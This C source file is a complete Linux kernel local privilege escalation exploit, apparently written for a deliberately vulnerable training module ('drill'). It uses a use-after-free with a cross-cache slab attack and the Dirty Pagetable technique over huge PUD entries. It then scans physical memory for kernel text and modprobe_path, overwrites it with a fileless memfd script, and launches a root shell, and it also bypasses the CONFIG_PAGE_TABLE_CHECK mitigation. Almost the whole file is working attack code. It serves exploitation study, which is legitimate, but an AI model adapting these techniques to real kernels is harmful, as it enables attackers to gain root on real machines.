/*
 * Funny experiments with Linux kernel exploitation:
 * a basic use-after-free exploit writing data to the freed `drill_item_t` struct.
 *
 * Only basic methods. Just for fun.
 *
 * You may compile the Linux kernel with these options
 * (they don't break the implemented cross-cache attack):
 *   - CONFIG_SLAB_BUCKETS
 *   - CONFIG_RANDOM_KMALLOC_CACHES
 *
 * This PoC performs the Dirty Pagetable attack via huge pages and gains LPE.
 *
 * You may also compile the kernel with CONFIG_PAGE_TABLE_CHECK and CONFIG_TRANSPARENT_HUGEPAGE,
 * since this PoC can bypass them combined.
 *
 * Ensure that KERNEL_TEXT_PATTERNS contains the first bytes of _text of your kernel.
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <stdlib.h>
#include <assert.h>
#include <sched.h>
#include <errno.h>
#include <sys/user.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <linux/if_alg.h>
#include <linux/limits.h>
#include "drill.h"

int do_cpu_pinning(int cpu_n)
{
	int ret = 0;
	cpu_set_t single_cpu;

	CPU_ZERO(&single_cpu);
	CPU_SET(cpu_n, &single_cpu);

	ret = sched_setaffinity(0, sizeof(single_cpu), &single_cpu);
	if (ret != 0) {
		perror("[-] sched_setaffinity");
		return EXIT_FAILURE;
	}

	printf("[+] pinned to CPU #%d\n", cpu_n);
	return EXIT_SUCCESS;
}

int act(int act_fd, int code, int n, char *args)
{
	char buf[DRILL_ACT_SIZE] = { 0 };
	size_t len = 0;
	ssize_t bytes = 0;

	if (args)
		snprintf(buf, DRILL_ACT_SIZE, "%d %d %s", code, n, args);
	else
		snprintf(buf, DRILL_ACT_SIZE, "%d %d", code, n);

	len = strlen(buf) + 1; /* with null byte */
	assert(len <= DRILL_ACT_SIZE);

	bytes = write(act_fd, buf, len);
	if (bytes <= 0) {
		perror("[-] write");
		return EXIT_FAILURE;
	}
	if (bytes != len) {
		printf("[-] wrote only %zd bytes to drill_act\n", bytes);
		return EXIT_FAILURE;
	}

	return EXIT_SUCCESS;
}

/*
 * Collect the needed info for a cross-cache attack:
 *
 *  - Get the number of objects per slab containing a vulnerable object
 *    (let's call it initial slab). For example,
 *    /sys/kernel/slab/kmalloc-rnd-01-96/objs_per_slab is 42.
 */
#define OBJS_PER_SLAB 42

/*
 *  - Get the number of per-CPU partial slabs in the initial kmem_cache
 *    (see it in the slub_set_cpu_partial() kernel function or simply in gdb).
 *    For example, kmem_cache.cpu_partial_slabs for kmalloc-rnd-01-96 is 6.
 */
#define CPU_PARTIAL_SLABS 6
#define CPU_PARTIAL_OBJS (OBJS_PER_SLAB * CPU_PARTIAL_SLABS)

/*
 *  - Get the required minimum number of per-node partial slabs in the initial kmem_cache.
 *    For example, /sys/kernel/slab/kmalloc-rnd-01-96/min_partial is 5.
 */
#define MIN_PARTIAL 5

/*
 *  - Calculate how many times we need to move per-CPU partial slabs to per-node
 *    partial slabs to fill at least min_partial. Without this step, an empty slab
 *    with the vulnerable object may stuck in the per-node partial list (cross-cache
 *    attack failure).
 */
#define CPU_PARTIAL_TO_NODE_PARTIAL_N ((MIN_PARTIAL + CPU_PARTIAL_SLABS - 1) / CPU_PARTIAL_SLABS)
#define NODE_PARTIAL_OBJS (OBJS_PER_SLAB * CPU_PARTIAL_SLABS * CPU_PARTIAL_TO_NODE_PARTIAL_N)

/*
 *  - Estimate the number of holes in the initial slab cache.
 *    It can't be precise because these number change.
 *    Calculate (num_objs - active_objs) from /proc/slabinfo for the initial slab cache:
 *      cat /proc/slabinfo |grep "kmalloc-rnd-..-96" | awk '{print $1, $3 - $2}'
 *    Take the biggest number of holes and multiply it by 2, for example (just to be safe).
 */
#define HOLES 450

/*
 * Perform a cross-cache attack:
 *  - prepare the page table infrastructure
 *  - pin the process to a single CPU
 *  - plug the holes in the initial slab cache
 *  - allocate objects for filling the per-node partial list later
 *  - allocate objects for filling the per-CPU partial list later
 *  - create new active slab, allocate objs_per_slab objects
 *  - allocate a vulnerable object
 *  - create new active slab, allocate objs_per_slab objects
 *  - free 1 out of each objs_per_slab objects in the slabs reserved for the per-node partial list
 *  - free (objs_per_slab * 2 - 1) objects before last object to free the slab with uaf object
 *  - free 1 out of each objs_per_slab objects in the slabs reserved for the per-CPU partial list
 *    (per-CPU partial list overflow pushed the slab with the uaf object to the page allocator)
 *  - create a PUD to reclaim the freed memory
 *  - perform uaf write using the dangling reference to the vulnerable object
 *  - change modprobe_path using the overwritten page table
 */

/*
 * This function returns the maximum RAM physical address on a x86_64 system
 * or 0 in case of a failure.
 * The address is extracted from the memory map provided by the firmware.
 * The address is inclusive (see Documentation/ABI/testing/sysfs-firmware-memmap for more info).
 * This function assumes that a single read() from sysfs gives full data, otherwise it fails.
 */
unsigned long get_max_ram_phys_addr(void)
{
	int i = 0;
	unsigned long max_addr = 0;

	for (i = 0;; i++) {
		int ret = 0;
		char path[64] = { 0 }; /* string with enough space for storing
					  /sys/firmware/memmap/%d/type or
					  /sys/firmware/memmap/%d/end */
		int fd = -1;
		ssize_t bytes = 0;
		char system_ram_type[] = "System RAM\n";
		char buf[32] = { 0 }; /* string with enough space for storing
					 system_ram_type or end address */
		unsigned long addr = 0;
		char newline = 0;

		ret = snprintf(path, sizeof(path), "/sys/firmware/memmap/%d/type", i);
		if (ret < 0 || (size_t)ret >= sizeof(path)) {
			printf("[-] failed to generate the memmap type path\n");
			return 0;
		}

		fd = open(path, O_RDONLY);
		if (fd < 0) {
			if (errno != ENOENT) {
				perror("[-] open memmap type failed");
				return 0;
			}
			break; /* we have handled all firmware memmap entries */
		}

		bytes = read(fd, buf, sizeof(buf) - 1);
		close(fd);
		if (bytes <= 0) {
			printf("[-] failed to read memmap type\n");
			return 0;
		}

		if (buf[bytes - 1] != '\n') {
			printf("[-] failed to read a full line from the memmap type\n");
			return 0;
		}

		buf[bytes] = 0; /* since read() didn't return a null-terminated string */

		/* Compare with system_ram_type including null byte */
		if (strncmp(buf, system_ram_type, sizeof(system_ram_type)) != 0)
			continue;

		ret = snprintf(path, sizeof(path), "/sys/firmware/memmap/%d/end", i);
		if (ret < 0 || (size_t)ret >= sizeof(path)) {
			printf("[-] failed to generate the memmap end path\n");
			return 0;
		}

		fd = open(path, O_RDONLY);
		if (fd < 0) {
			perror("[-] open memmap end failed");
			return 0;
		}

		bytes = read(fd, buf, sizeof(buf) - 1);
		close(fd);
		if (bytes <= 0) {
			printf("[-] failed to read memmap end address\n");
			return 0;
		}

		buf[bytes] = 0; /* since read() didn't return a null-terminated string */

		if (sscanf(buf, "%lx%c", &addr, &newline) != 2) {
			printf("[-] invalid memmap end address\n");
			return 0;
		}

		if (newline != '\n') {
			printf("[-] failed to read a full line from the memmap end\n");
			return 0;
		}

		if (addr > max_addr)
			max_addr = addr;
	}

	if (max_addr == 0)
		printf("[-] failed to read memmap RAM entries\n");

	return max_addr;
}

/* clang-format off */
#define PTE_INDEX_TO_VIRT(i) ((unsigned long)i << 12)
#define PMD_INDEX_TO_VIRT(i) ((unsigned long)i << 21)
#define PUD_INDEX_TO_VIRT(i) ((unsigned long)i << 30)
#define PGD_INDEX_TO_VIRT(i) ((unsigned long)i << 39)
#define PT_INDICES_TO_VIRT(pgd_index, pud_index, pmd_index, pte_index, page_index) \
		(void *)(PGD_INDEX_TO_VIRT(pgd_index) + \
			 PUD_INDEX_TO_VIRT(pud_index) + \
			 PMD_INDEX_TO_VIRT(pmd_index) + \
			 PTE_INDEX_TO_VIRT(pte_index) + \
			 (unsigned long)page_index)
/* clang-format on */

#define PT_ENTRIES (PAGE_SIZE / 8)

/* From include/linux/huge_mm.h */
#define PUD_SIZE (1UL << 30)

/* Page table bits: Huge | Dirty | Accessed | User | Write | Present */
#define PT_BITS 0xe7lu

#define PGD_N 64

#define MAGIC_VAL 0xc001c0ffeebadbadlu

int prepare_page_tables(void)
{
	int fd = -1;
	unsigned long *addr = NULL;
	long i = 0;

	printf("[!] preparing page tables\n");

	/*
	 * Let's use POSIX shared memory to keep the memory mapping
	 * after the exploit process finishes. That is needed to bypass
	 * the CONFIG_PAGE_TABLE_CHECK mitigation.
	 */
	fd = shm_open("/notavirus", O_CREAT | O_RDWR, 0666);
	if (fd < 0) {
		perror("[-] shm_open");
		return EXIT_FAILURE;
	}

	/* Set the size of the created shared memory object */
	if (ftruncate(fd, PAGE_SIZE) < 0) {
		perror("[-] ftruncate");
		return EXIT_FAILURE;
	}

	printf("[+] shared memory object is created\n");

	/*
	 * Prepare the resources for PUD that will later reclaim
	 * the freed slab containing UAF object.
	 */
	for (i = 0; i < PT_ENTRIES; i++) {
		addr = mmap(PT_INDICES_TO_VIRT(PGD_N, i, 0, 0, 0), PAGE_SIZE, PROT_WRITE,
			    MAP_FIXED | MAP_SHARED, fd, 0);
		if (addr == MAP_FAILED) {
			perror("[-] mmap");
			return EXIT_FAILURE;
		}
	}
	printf("[+] mmap 4 KiB for each PUD entry: from %p to %p\n",
	       PT_INDICES_TO_VIRT(PGD_N, 0, 0, 0, 0), PT_INDICES_TO_VIRT(PGD_N, i, 0, 0, 0));

	return EXIT_SUCCESS;
}

#define TLB_FLUSH_IN_PROGRESS 0
#define TLB_FLUSH_DONE 1

/* See https://pwning.tech/nftables/#47-tlb-flushing */
int flush_tlb(void *addr, size_t len)
{
	pid_t cpid = -1;
	pid_t w = -1;
	int wstatus = 0;

	cpid = fork();
	if (cpid < 0) {
		perror("[-] fork");
		return EXIT_FAILURE;
	}

	if (cpid == 0) {
		int ret = munmap(addr, len);

		if (ret < 0) {
			perror("[-] munmap");
			exit(EXIT_FAILURE);
		}

		exit(EXIT_SUCCESS);
	}

	w = waitpid(cpid, &wstatus, 0);
	if (w < 0) {
		perror("[-] waitpid");
		return EXIT_FAILURE;
	}

	if (!WIFEXITED(wstatus)) {
		printf("[-] child didn't exit normally\n");
		return EXIT_FAILURE;
	}

	if (WEXITSTATUS(wstatus) != EXIT_SUCCESS) {
		printf("[-] child failed\n");
		return EXIT_FAILURE;
	}

	printf("[+] TLB is flushed\n");

	return EXIT_SUCCESS;
}

/*
 * Overwrite one entry in PUD, which reclaimed the UAF memory.
 * This entry will point to a GiB huge page.
 * Then perform a massive TLB flush.
 */
int pud_write(unsigned long phys_addr, long uaf_n, int act_fd)
{
	unsigned long pud_entry_val = phys_addr + PT_BITS;
	char act_args[DRILL_ACT_SIZE] = { 0 };
	int ret = EXIT_FAILURE;

	printf("[!] writing 0x%lx to PUD (will point to phys addr range 0x%lx-0x%lx)\n",
	       pud_entry_val, phys_addr, phys_addr + PUD_SIZE);

	/* DRILL_ACT_SAVE_VAL with 0 as 2nd argument starts at the offset 16 */
	snprintf(act_args, sizeof(act_args), "0x%lx 0", pud_entry_val);
	ret = act(act_fd, DRILL_ACT_SAVE_VAL, uaf_n, act_args);
	if (ret == EXIT_FAILURE)
		return EXIT_FAILURE;
	printf("[+] DRILL_ACT_SAVE_VAL\n");

	ret = flush_tlb(PT_INDICES_TO_VIRT(PGD_N, 0, 0, 0, 0), PT_ENTRIES * PUD_SIZE);
	return ret;
}

/* From include/linux/kmod.h */
#define KMOD_PATH_LEN 256

int get_modprobe_path(char *buf, size_t buf_size)
{
	int fd = -1;
	ssize_t bytes = 0;
	int ret = EXIT_FAILURE;
	size_t len = 0;

	fd = open("/proc/sys/kernel/modprobe", O_RDONLY);
	if (fd < 0) {
		perror("[-] open modprobe");
		return EXIT_FAILURE;
	}

	bytes = read(fd, buf, buf_size);
	buf[buf_size - 1] = 0;

	ret = close(fd);
	if (ret != 0)
		perror("[-] close modprobe");

	if (bytes < 0) {
		perror("[-] read modprobe");
		return EXIT_FAILURE;
	}

	len = strlen(buf);
	if (len < 1) {
		printf("[-] invalid contents of /proc/sys/kernel/modprobe\n");
		return EXIT_FAILURE;
	}
	if (buf[len - 1] != '\n') {
		printf("[-] unexpected contents of /proc/sys/kernel/modprobe\n");
		return EXIT_FAILURE;
	}
	buf[len - 1] = 0; /* skip the line feed '\n' */

	return EXIT_SUCCESS;
}

/* clang-format off */
/*
 * The first 16 bytes of kernel _text. Must be collected on a live boot via gdb, tested on:
 *  1. Dozens of v6.x.x defconfig kernels,
 *  2. Ubuntu 6.12.28, 6.10.11, 6.6.89,
 *  3. Debian 6.12.25, 6.11.6, 6.1.10.
 */
#define KERNEL_TEXT_PATTERNS                                                  \
	{ "\x49\x89\xf7\x48\x8d\x25\x4e\x3f\xa0\x01\xb9\x01\x01\x00\xc0\x48", \
	  "\x49\x89\xf7\x48\x8d\x25\x4e\x3f\xa0\x01\x48\x8d\x3d\xef\xff\xff", \
	  "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90", \
	  "\xfc\x0f\x01\x15\xa0\xdc\x77\x03\xb8\x10\x00\x00\x00\x8e\xd8\x8e", \
	  "\x48\x8d\x25\x51\x3f\xa0\x01\x48\x8d\x3d\xf2\xff\xff\xff\xb9\x01" }

/*
 * Some instructions contain a 4-byte displacement:
 *
 *   48 8d 25 XX XX XX XX - lea rsp, [rip + disp32]
 *   48 8d 3d XX XX XX XX - lea rdi, [rip + disp32]
 *   0f 01 15 XX XX XX XX - lgdt [rip + disp32]
 *
 * Those bytes may vary between kernel builds and even boots.
 */
#define KERNEL_TEXT_MASKS        \
	{ "xxxxxx????xxxxxx",    \
	  "xxxxxx????xxx???",    \
	  "xxxxxxxxxxxxxxxx",    \
	  "xxxx????xxxxxxxx",    \
	  "xxx????xxx????xx" }
/* clang-format on */

#define KERNEL_TEXT_PATTERN_LEN 16

int is_kernel_text(void *addr)
{
	char *patterns[] = KERNEL_TEXT_PATTERNS;
	char *masks[] = KERNEL_TEXT_MASKS;
	size_t n = sizeof(patterns) / sizeof(char *);
	size_t i = 0;
	size_t j = 0;
	char *bytes = addr;

	for (i = 0; i < n; i++) {
		for (j = 0; j < KERNEL_TEXT_PATTERN_LEN; j++) {
			if (masks[i][j] == '?')
				continue;
			if (bytes[j] != patterns[i][j])
				break;
		}
		if (j == KERNEL_TEXT_PATTERN_LEN)
			return 1;
	}
	return 0;
}

/* Default value from arch/x86/Kconfig */
#define CONFIG_PHYSICAL_ALIGN 0x200000

void *memmem_modprobe_path_bruteforce(void *memory, size_t memory_size)
{
	int ret = EXIT_FAILURE;
	char *start = memory;
	char *end = start + memory_size;
	size_t offset = 0;
	char *kernel_text = NULL;
	char modprobe_path[KMOD_PATH_LEN] = { 0 };
	size_t modprobe_path_len = 0;
	char *modprobe_path_uaddr = NULL;

	/*
	 * We search for kernel _text first.
	 * It is always aligned by CONFIG_PHYSICAL_ALIGN.
	 */
	printf("[!] searching kernel _text and modprobe_path in %p-%p\n", start, end);
	while (offset < memory_size) {
		if (is_kernel_text(start + offset)) {
			kernel_text = start + offset;
			break;
		}
		offset += CONFIG_PHYSICAL_ALIGN;
	}
	if (kernel_text == NULL) {
		printf("[-] kernel _text is not found in this memory region\n");
		return NULL;
	}
	printf("[+] kernel _text is found at %p, now search modprobe_path\n", kernel_text);

	ret = get_modprobe_path(modprobe_path, sizeof(modprobe_path));
	if (ret == EXIT_FAILURE)
		return NULL;

	printf("[!] original modprobe_path: %s\n", modprobe_path);

	if (modprobe_path[0] != '/') {
		printf("[-] unexpected modprobe_path\n");
		return NULL;
	}

	modprobe_path_len = strlen(modprobe_path);

	start = kernel_text;
	while (start < end) {
		modprobe_path_uaddr = memmem(start, end - start, modprobe_path, modprobe_path_len);
		if (modprobe_path_uaddr == NULL) {
			printf("[-] modprobe_path is not found in this memory region\n");
			return NULL;
		}
		printf("[+] found modprobe_path candidate at %p\n", modprobe_path_uaddr);

		/* Test overwriting modprobe_path */
		modprobe_path_uaddr[0] = 'x';
		ret = get_modprobe_path(modprobe_path, sizeof(modprobe_path));
		/* Return the initial value back for now */
		modprobe_path_uaddr[0] = '/';
		if (ret == EXIT_FAILURE)
			return NULL;

		if (modprobe_path[0] == 'x') {
			printf("[+] testing modprobe_path overwriting succeeded\n");
			return modprobe_path_uaddr;
		}

		printf("[!] modprobe_path overwriting failed, try the next candidate\n");
		/*
		 * We should search till the end of this GiB, since KERNEL_IMAGE_SIZE
		 * is 1 GiB (if KASLR is enabled). See arch/x86/include/asm/page_64_types.h
		 * in the kernel source code for more information.
		 */
		start = modprobe_path_uaddr + 1;
	}

	printf("[-] modprobe_path is not found in this memory region\n");
	return NULL;
}

/* Fileless approach */
int prepare_privesc_script(char *path, size_t path_size, char *modprobe_path)
{
	pid_t pid = getpid();
	int script_fd = -1;
	int shell_stdin_fd = -1;
	int shell_stdout_fd = -1;
	int ret = EXIT_FAILURE;

	script_fd = memfd_create("", MFD_CLOEXEC);
	if (script_fd < 0) {
		perror("[-] memfd_create");
		return EXIT_FAILURE;
	}

	shell_stdin_fd = dup(STDIN_FILENO);
	if (shell_stdin_fd < 0) {
		perror("[-] dup");
		return EXIT_FAILURE;
	}

	shell_stdout_fd = dup(STDOUT_FILENO);
	if (shell_stdout_fd < 0) {
		perror("[-] dup");
		return EXIT_FAILURE;
	}

	ret = dprintf(script_fd,
		      "#!/bin/sh\n"
		      "echo \"%s\" > /proc/sys/kernel/modprobe\n"
		      "/bin/sh 0</proc/%u/fd/%u 1>/proc/%u/fd/%u 2>&1\n",
		      modprobe_path, pid, shell_stdin_fd, pid, shell_stdout_fd);
	if (ret < 0) {
		perror("[-] dprintf for privesc_script");
		return EXIT_FAILURE;
	}

	ret = lseek(script_fd, 0, SEEK_SET);
	if (ret < 0) {
		perror("[-] lseek for privesc_script");
		return EXIT_FAILURE;
	}

	ret = snprintf(path, path_size, "/proc/%i/fd/%i", pid, script_fd);
	if (ret < 0) {
		perror("[-] snprintf for privesc_script path");
		return EXIT_FAILURE;
	}
	if (ret >= path_size) {
		printf("[-] snprintf for privesc_script path: truncated\n");
		return EXIT_FAILURE;
	}

	printf("[+] privesc script is prepared at %s\n", path);
	return EXIT_SUCCESS;
}

/* See https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch */
void trigger_modprobe_sock(void)
{
	struct sockaddr_alg sa = { .salg_family = AF_ALG, .salg_type = "dummy" };
	int alg_fd = -1;

	printf("[!] triggering modprobe using AF_ALG socket to launch the root shell...\n");
	alg_fd = socket(AF_ALG, SOCK_SEQPACKET, 0);
	bind(alg_fd, (struct sockaddr *)&sa, sizeof(sa));
	printf("[!] root shell is finished\n");

	if (alg_fd >= 0) {
		if (close(alg_fd) < 0)
			perror("[-] close alg_fd");
	}
}

int main(void)
{
	int result = EXIT_FAILURE;
	int ret = EXIT_FAILURE;
	char modprobe_path[KMOD_PATH_LEN] = { 0 };
	char privesc_script_path[KMOD_PATH_LEN] = { 0 };
	int act_fd = -1;
	long i = 0;
	long current_n = 0;
	long reserved_from_n = 0;
	long uaf_n = 0;
	unsigned long phys_addr = 0;
	unsigned long max_ram_phys_addr = 0;

	printf("begin as: uid=%d, euid=%d\n", getuid(), geteuid());

	max_ram_phys_addr = get_max_ram_phys_addr();
	if (!max_ram_phys_addr)
		goto end;

	printf("[!] maximum RAM physical address: 0x%lx\n", max_ram_phys_addr);

	ret = prepare_page_tables();
	if (ret == EXIT_FAILURE)
		goto end;

	ret = get_modprobe_path(modprobe_path, sizeof(modprobe_path));
	if (ret == EXIT_FAILURE)
		goto end;

	ret = prepare_privesc_script(privesc_script_path, sizeof(privesc_script_path),
				     modprobe_path);
	if (ret == EXIT_FAILURE)
		goto end;

	act_fd = open("/proc/drill_act", O_WRONLY);
	if (act_fd < 0) {
		perror("[-] open drill_act");
		goto end;
	}
	printf("[+] drill_act is opened\n");

	if (do_cpu_pinning(0) == EXIT_FAILURE)
		goto end;

	printf("[!] the cross-cache settings:\n");
	printf("\t OBJS_PER_SLAB: %d\n", OBJS_PER_SLAB);
	printf("\t CPU_PARTIAL_SLABS: %d\n", CPU_PARTIAL_SLABS);
	printf("\t CPU_PARTIAL_OBJS: %d\n", CPU_PARTIAL_OBJS);
	printf("\t MIN_PARTIAL: %d\n", MIN_PARTIAL);
	printf("\t CPU_PARTIAL_TO_NODE_PARTIAL_N: %d\n", CPU_PARTIAL_TO_NODE_PARTIAL_N);
	printf("\t NODE_PARTIAL_OBJS: %d\n", NODE_PARTIAL_OBJS);
	printf("\t HOLES: %d\n", HOLES);

	printf("[!] plug the holes in the initial slab cache\n");
	for (i = 0; i < HOLES; i++) {
		if (act(act_fd, DRILL_ACT_ALLOC, current_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_ALLOC\n");
			goto end;
		}
	}
	current_n += i;
	printf("[+] done, current_n: %ld (next for allocating)\n", current_n);
	reserved_from_n = current_n;

	printf("[!] allocate objects for filling the per-node partial list later\n");
	for (i = 0; i < NODE_PARTIAL_OBJS; i++) {
		if (act(act_fd, DRILL_ACT_ALLOC, current_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_ALLOC\n");
			goto end;
		}
	}
	current_n += i;
	printf("[+] done, current_n: %ld (next for allocating)\n", current_n);

	printf("[!] allocate objects for filling the per-CPU partial list later\n");
	for (i = 0; i < CPU_PARTIAL_OBJS; i++) {
		if (act(act_fd, DRILL_ACT_ALLOC, current_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_ALLOC\n");
			goto end;
		}
	}
	current_n += i;
	printf("[+] done, current_n: %ld (next for allocating)\n", current_n);

	printf("[!] create new active slab, allocate objs_per_slab objects\n");
	for (i = 0; i < OBJS_PER_SLAB; i++) {
		if (act(act_fd, DRILL_ACT_ALLOC, current_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_ALLOC\n");
			goto end;
		}
	}
	current_n += i;
	printf("[+] done, current_n: %ld (next for allocating)\n", current_n);

	printf("[!] allocate a vulnerable object\n");
	if (act(act_fd, DRILL_ACT_ALLOC, current_n, NULL) == EXIT_FAILURE) {
		printf("[-] DRILL_ACT_ALLOC\n");
		goto end;
	}
	uaf_n = current_n;
	current_n++;
	printf("[+] done, uaf_n: %ld, current_n: %ld (next for allocating)\n", uaf_n, current_n);

	printf("[!] create new active slab, allocate objs_per_slab objects\n");
	for (i = 0; i < OBJS_PER_SLAB; i++) {
		if (act(act_fd, DRILL_ACT_ALLOC, current_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_ALLOC\n");
			goto end;
		}
	}
	current_n += i;
	printf("[+] done, current_n: %ld (next for allocating)\n", current_n);

	printf("[!] free 1 out of each objs_per_slab objects in the slabs reserved for the per-node partial list\n");
	for (i = 0; i < NODE_PARTIAL_OBJS; i += OBJS_PER_SLAB) {
		if (act(act_fd, DRILL_ACT_FREE, reserved_from_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_FREE\n");
			goto end;
		}
	}
	printf("[+] done, next partial slab will push the per-CPU partial slabs to the per-node partial list\n");

	printf("[!] free (objs_per_slab * 2 - 1) objects before last object to free the slab with uaf object\n");
	current_n--; /* point to the last allocated */
	current_n--; /* don't free the last allocated to keep this active slab */
	for (i = 0; i < OBJS_PER_SLAB * 2 - 1; i++) {
		if (act(act_fd, DRILL_ACT_FREE, current_n - i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_FREE\n");
			goto end;
		}
	}
	current_n -= i;
	assert(current_n < uaf_n); /* to be sure that the uaf object has been freed here */
	printf("[+] done, current_n: %ld (next for freeing)\n", current_n);

	printf("[!] free 1 out of each objs_per_slab objects in the slabs reserved for the per-CPU partial list\n");
	for (i = NODE_PARTIAL_OBJS; i < NODE_PARTIAL_OBJS + CPU_PARTIAL_OBJS; i += OBJS_PER_SLAB) {
		if (act(act_fd, DRILL_ACT_FREE, reserved_from_n + i, NULL) == EXIT_FAILURE) {
			printf("[-] DRILL_ACT_FREE\n");
			goto end;
		}
	}
	/* Now current_n should point to the first element after the reserved slabs */
	assert(reserved_from_n + i == current_n);
	printf("[+] done, per-CPU partial list overflow pushed the slab with the uaf object to the page allocator\n");

	printf("[!] create a PUD to reclaim the freed memory\n");
	for (i = 0; i < PT_ENTRIES; i++) {
		unsigned long *addr = PT_INDICES_TO_VIRT(PGD_N, i, 0, 0, 0);

		/* Allocate and populate a new PUD */
		*addr = MAGIC_VAL;
	}
	printf("[+] PUD has been created\n");

	printf("[!] perform uaf write using the dangling reference to the vulnerable object\n");
	/* Start from the first GiB of physical memory */
	ret = pud_write(phys_addr, uaf_n, act_fd);
	if (ret == EXIT_FAILURE)
		goto repair;

	for (i = 0; i < PT_ENTRIES; i++) {
		unsigned long *addr = PT_INDICES_TO_VIRT(PGD_N, i, 0, 0, 0);
		unsigned long val = *addr;
		char *modprobe_path_uaddr = NULL;
		size_t new_len = 0;
		long j = 0;

		if (val == MAGIC_VAL)
			continue;

		printf("[+] corrupted PUD entry is detected, now search modprobe_path\n");
		for (j = 0; j < max_ram_phys_addr / PUD_SIZE + 1; j++) {
			/* Initially, PUD entry points to the first GiB of physical memory */
			if (j != 0) {
				/* Let's try the next GiB of physical memory */
				phys_addr += PUD_SIZE;
				ret = pud_write(phys_addr, uaf_n, act_fd);
				if (ret == EXIT_FAILURE)
					goto repair;
			}

			/*
			 * pud_write() has added a GiB huge page to the virtual address space.
			 * Let's scan it to find the kernel _text and then modprobe_path.
			 */
			modprobe_path_uaddr = memmem_modprobe_path_bruteforce(addr, PUD_SIZE);
			if (modprobe_path_uaddr != NULL)
				break;
		}

		if (modprobe_path_uaddr == NULL)
			break;

		new_len = strlen(privesc_script_path);
		if (new_len + 1 > KMOD_PATH_LEN) {
			printf("[-] not enough bytes in modprobe_path\n");
			break;
		}

		printf("[!] change modprobe_path using the overwritten page table\n");
		memcpy(modprobe_path_uaddr, privesc_script_path, new_len + 1); /* with null byte */
		printf("[+] modprobe_path is changed to %s\n", privesc_script_path);

		/* Launch the root shell */
		trigger_modprobe_sock();
		result = EXIT_SUCCESS;
		goto repair; /* root shell is finished */
	}

	printf("[-] failed to find / overwrite / trigger modprobe\n");

repair:
	/*
	 * Bypass the CONFIG_PAGE_TABLE_CHECK on page table freeing.
	 * To do so, write 0 to the corrupted page table entry
	 * to make pud_none_or_clear_bad() called in zap_pud_range().
	 * That allows to skip the checks.
	 */
	act(act_fd, DRILL_ACT_SAVE_VAL, uaf_n, "0x0 0");

end:
	if (act_fd >= 0) {
		ret = close(act_fd);
		if (ret != 0)
			perror("[-] close act_fd");
	}

	return result;
}
